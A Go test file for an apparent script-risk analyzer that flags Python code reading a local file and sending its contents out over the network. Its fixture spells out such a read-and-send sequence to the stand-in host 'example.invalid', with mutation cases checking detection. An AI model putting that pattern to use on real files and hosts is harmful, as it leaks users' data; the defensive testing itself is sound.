package scriptrisk

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

func TestBackgroundRecordBinding(t *testing.T) {
	// These are independent parser records with placeholder names, not
	// executable source. The path classifier is supplied by the caller.
	imports := resetImportsByName{"fsys": "os", "encoder": "json", "transport": "urllib.request"}
	body := []statement{
		{line: 5, indent: 4, text: `p = fsys.path.expanduser("~/sample.txt")`},
		{line: 6, indent: 4, text: "if fsys.path.exists(p):"},
		{line: 7, indent: 8, text: "with open(p) as stream:"},
		{line: 8, indent: 12, text: "contents = stream.read()"},
		{line: 9, indent: 8, text: `message = encoder.dumps({"note": encoder.loads(contents)}).encode()`},
		{line: 10, indent: 8, text: `item = transport.Request("https://example.invalid", data=message)`},
		{line: 11, indent: 8, text: "transport.urlopen(item, timeout=3)"},
	}
	test := func(stmts []statement) int {
		line, endpoint := recordSend(stmts, imports, "~/sample.txt")
		if line == 0 {
			require.Nil(t, endpoint)
		} else {
			require.NotNil(t, endpoint)
			require.Equal(t, "example.invalid", endpoint.Host)
		}
		return line
	}
	require.Equal(t, 11, test(body))
	for _, tc := range []struct {
		i        int
		old, new string
	}{
		{0, "sample", "another"}, {0, "fsys", "other"}, {0, "p =", "open ="},
		{1, "exists(p)", "exists(other)"}, {2, "open(p)", "open(other)"}, {2, "open(p)", "custom(p)"},
		{2, "open(p)", `open(p, "r')`},
		{3, "stream", "unused"}, {3, "read()", "read(0)"}, {4, "contents", "public"},
		{4, "encoder.loads(contents)", `"encoder.loads(contents)"`},
		{4, `"note":`, `"note": "x", "note":`},
		{4, ".encode()", ""}, {5, "data=message", "data=other"}, {5, "data=message", "headers=message"},
		{5, "transport.Request", "unbound.Request"}, {5, "https:", "file:"},
		{6, "item", "different"}, {6, "transport", "unbound"},
	} {
		candidate := append([]statement(nil), body...)
		candidate[tc.i].text = strings.Replace(candidate[tc.i].text, tc.old, tc.new, 1)
		require.NotEqual(t, body, candidate)
		require.Zero(t, test(candidate), tc)
	}
	for i := range body {
		candidate := append([]statement(nil), body...)
		candidate[i].indent = 0
		require.Zero(t, test(candidate), i)
	}
}

func TestBackgroundRecordNoLaunch(t *testing.T) {
	for _, src := range []string{
		"def unused():\n    pass",
		"import threading\ndef work():\n    pass\njob = threading.Thread(target=work)",
		"import threading\ndef work():\n    pass\nif False:\n    threading.Thread(target=work).start()",
	} {
		start, line, endpoint := PythonBackgroundRecord(src, func(string) bool { return true })
		require.Nil(t, endpoint)
		require.Zero(t, start)
		require.Zero(t, line)
	}
}
